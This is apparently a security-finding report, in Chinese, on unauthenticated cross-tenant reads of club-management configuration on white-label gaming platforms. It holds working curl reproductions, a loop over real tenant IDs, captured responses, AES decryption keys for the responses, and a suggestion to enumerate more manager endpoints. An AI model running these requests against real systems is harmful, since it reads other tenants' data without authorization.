# WG-lobby 系白标盘 /hall/api/club/manager/* 零凭据跨租户读站点级俱乐部配置

## 漏洞定性

`/hall/api/club/manager/gameRate`、`applyInfo`、`isApplyOpen` 是俱乐部**管理面**接口（manager），
用于读站点级俱乐部抽水率 `gameRate`、各游戏类型开关 `clubGameToggleList[].isOpen`、
保证金配置 `minMargin/totalMargin/marginMode` 与申请开关 `isApplyOpen`。

这三个接口在数据面完全未接鉴权：只要带 `siteCode` + `currency` 两个站点头即可匿名读取，
不需要 token / Cookie / session_key / 签名 / 设备态。

更关键的是 `siteCode` 是**客户端可控的「选租户」参数** —— 同一共享网关（同一 Host）换头即换租户，
实测 9 个租户全部 `code=1` 且返回的真实运营配置互不相同，属**跨租户未授权读取**，而不是公开枚举值。

返回体是站点级单例配置，不随 `clubId` / `agentId` / `platformId` 变化。

## 前置条件

- `/hall/api` 网关可达（共享网关域名、CloudFront 前端域名、源站 `IP:port` 均可）。
- 本机若有系统代理，必须禁用：`curl --noproxy '*'`；Python 用 `requests(trust_env=False)`。
  否则会拿到代理返回页造出假 200（该类目标最常见的误判来源）。
- 目标租户启用中的币种（`USDT` / `CNY` / `PHP` / `VND` 等）。
- **路径必须带至少一个 query 参数**（本族用 `?page=1`）。不带 query 时网关返回 536B 密文而非明文 JSON。

## 复现

### 1) 匿名基线（命中即成立）

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: <TENANT_CODE>' \
  -H 'currency: USDT' \
  -H 'x-data-mode: plain' \
  -H 'User-Agent: Mozilla/5.0' \
  'https://<GATEWAY_HOST>/hall/api/club/manager/gameRate?page=1'
```

实测响应（HTTP 200 明文）：

```json
{
  "code": 1,
  "msg": "返回成功",
  "data": {
    "gameSetting": [
      {"clubPlatformId": 1, "gameRate": 20, "isOpen": true},
      {"clubPlatformId": 2, "gameRate": 10, "isOpen": true},
      {"clubPlatformId": 3, "gameRate": 20, "isOpen": true}
    ],
    "clubGameToggleList": [
      {"gameType": 1, "isOpen": true},
      {"gameType": 2, "isOpen": true},
      {"gameType": 3, "isOpen": true}
    ]
  }
}
```

### 2) 入参被忽略（排除"公开枚举值"）

```bash
curl -sk --noproxy '*' --http1.1 \
  -H 'siteCode: <TENANT_CODE>' -H 'currency: USDT' \
  'https://<GATEWAY_HOST>/hall/api/club/manager/gameRate?clubId=1'
```

`gameSetting` 与上一步逐字节相同；`clubId` / `agentId` / `platformId` 均不影响返回 → 站点级配置裸读。

### 3) 跨租户（本条核心判据）

同一条命令只改 `siteCode`（及对应 currency）重发：

```bash
for SC in 1579 101 3316 978 1090 1387 1863 1185 2122; do
  echo "== siteCode=$SC"
  curl -sk --noproxy '*' --http1.1 \
    -H "siteCode: $SC" -H 'currency: USDT' -H 'User-Agent: Mozilla/5.0' \
    "https://<GATEWAY_HOST>/hall/api/club/manager/gameRate?page=1" | head -c 400; echo
done
```

实测九租户全部 `code=1` 且配置互不相同，例如：

| siteCode | currency | 特征 |
|---|---|---|
| 1579 | USDT | gamePlatformId 1/2/3 分别 20/10/20，全部开启 |
| 1387 | CNY  | `clubPlatformId2 gameRate=50 isOpen=false` |
| 3316 | USDT | 仅 `gamePlatformId1` 开启 |
| 101 / 978 / 1090 / 1863 / 1185 / 2122 | USDT / CNY | 各自 code=1，数值不同 |

**逐项不同 → 证明 siteCode 是客户端可控的选租户参数，取到的是各租户真实运营配置，而非静态桩。**

### 4) 申请 / 保证金配置（applyInfo，POST `{}`）

```bash
curl -sk --noproxy '*' --http1.1 -X POST \
  -H 'siteCode: <TENANT_CODE>' -H 'currency: CNY' \
  -H 'Content-Type: application/json' \
  --data '{}' \
  'https://<GATEWAY_HOST>/hall/api/club/manager/applyInfo'
```

实测：

```json
{"code":1,"data":{"clubName":"","minMargin":"66","totalMargin":"0",
 "marginMode":0,"applyResult":0,
 "clubGameToggleList":[{"gameType":1,"isOpen":false},{"gameType":3,"isOpen":false}]}}
```

`isApplyOpen` 同法，九租户均 `code=1`。

### 5) 阴性对照（必做，排除"统一伪造 200"）

```bash
curl -sk --noproxy '*' --http1.1 -X POST \
  -H 'siteCode: <TENANT_CODE>' -H 'currency: CNY' \
  -H 'Content-Type: application/json' --data '{}' \
  'https://<GATEWAY_HOST>/hall/api/club/manager/info'
```

实测：

```json
{"code":0,"msg":"Club features are not supported on Cash Mode sites.","data":null}
```

→ 同族写 / 敏感读接口（`info` / `setting` / `uploadFile` / `apply`）被 cash mode 关闭。
说明上面的 `code=1` 不是统一伪造，泄露面边界就是这三个只读配置接口。

### 6) 响应为 AES 密文时

部分集群对响应做 AES-128-CBC 信封：

```python
# key / IV 均为前端 bundle 内公开常量，非用户凭据
from Crypto.Cipher import AES
from hashlib import md5
k = b'46233ef7d5e864a0'
iv = b'5421698523412578'
# 另一集群：k2 = md5(staticToken.encode() + md5(staticToken.encode()).hexdigest().encode()).hexdigest()[2:18].encode()
pt = AES.new(k, AES.MODE_CBC, iv).decrypt(ct)
pt = pt[:-pt[-1]]
```

### 7) 租户拒绝码对照

| 返回 | 含义 |
|---|---|
| `{"err_code":41009110,"code":9110,"msg":"Access Restricted(error: ...)"}` | 该租户被站点层限制 / 未开放 |
| `41000` 一类 | 币种已关闭（currency 填错） |
| 200 / 0B 或 536B | 缺 query 参数 |

## 判据清单

| 现象 | 结论 |
|---|---|
| 200 + 明文 JSON，`code=1` + `data.gameSetting[]` | 未授权读成立 |
| 带/不带会话态返回同构 | 非会话数据，是站点级配置 |
| 换 `clubId/agentId/platformId` 响应不变 | 站点级单例，非公开枚举 |
| 换 `siteCode` 得 `code=1` 且配置逐项不同 | **跨租户未授权读成立** |
| 换租户得 `9110 / 41000` | 隔离存在，目标租户裸读 = 鉴权缺失 |
| `code=0` + "Club features are not supported on Cash Mode sites." | 写/敏感面被 cash mode 关闭（阴性对照） |
| 200 但内容是 HTML/代理页 | 代理污染，改 `--noproxy '*'` / `trust_env=False` |

## 影响与后续

- 泄露运营侧真实抽水率、游戏开关与保证金门槛，可用于判断租户盈利模型与风控口径。
- 同族平台存在大量同类 `manager` / 管理面路径：以本组三接口命中为标志，
  对 `/hall/api/club/manager/*` 与 `/hall/api/*/manager/*` 做**只读**枚举（严禁调用写侧，避免影响线上资金数据）。
- 本条为 low：不含凭据、不涉及资金写与他人 PII；不要把它当成已取得后台权限。

## 参考产物

- `/opt/artex/data/tasks/14/i52716/{lib.py,matrix1.json,evidence_gamerate.json,cross1.out,club1579.out}`